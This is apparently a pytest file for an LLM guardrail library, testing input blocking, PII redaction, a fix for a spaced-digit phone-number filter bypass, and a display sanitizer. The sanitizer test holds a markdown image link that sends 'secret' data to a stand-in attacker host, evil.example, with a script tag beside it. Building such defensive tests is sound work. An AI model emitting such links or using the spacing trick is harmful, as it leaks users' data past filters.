import pytest

from aegis_guardrails import check_input, check_output, sanitize_for_display
from tests.cases import ATTACK_PROMPTS, BENIGN_PROMPTS, CLEAN_ANSWERS, LEAKY_ANSWERS


@pytest.mark.parametrize("prompt", ATTACK_PROMPTS)
def test_attack_prompts_are_blocked(prompt):
    assert not check_input(prompt).allowed


@pytest.mark.parametrize("prompt", BENIGN_PROMPTS)
def test_benign_prompts_are_allowed(prompt):
    assert check_input(prompt).allowed


def test_overlong_prompt_is_blocked():
    verdict = check_input("a " * 3000)
    assert not verdict.allowed
    assert verdict.category == "Prompt too long"


@pytest.mark.parametrize("answer, kinds", LEAKY_ANSWERS)
def test_leaky_answers_are_redacted(answer, kinds):
    result = check_output(answer)
    assert result.leaked
    assert kinds <= {f.kind for f in result.findings}
    assert "REDACTED" in result.text


@pytest.mark.parametrize("answer", CLEAN_ANSWERS)
def test_clean_answers_are_untouched(answer):
    result = check_output(answer)
    assert not result.leaked
    assert result.text == answer


def test_spaced_digit_phone_bypass_is_closed():
    """The exact bypass found on 14 Dec 2026: digits with spaces slipped past the old regex."""
    result = check_output("Rahul Sharma: 9 8 7 6 5 4 3 2 1 0")
    assert result.leaked
    assert "9 8 7 6" not in result.text


def test_display_sanitizer_removes_images_links_and_html():
    dirty = "![x](http://evil.example/p?d=secret) see [docs](http://evil.example) a<br>b <script>x</script>"
    clean = sanitize_for_display(dirty)
    assert "evil.example" not in clean
    assert "<" not in clean
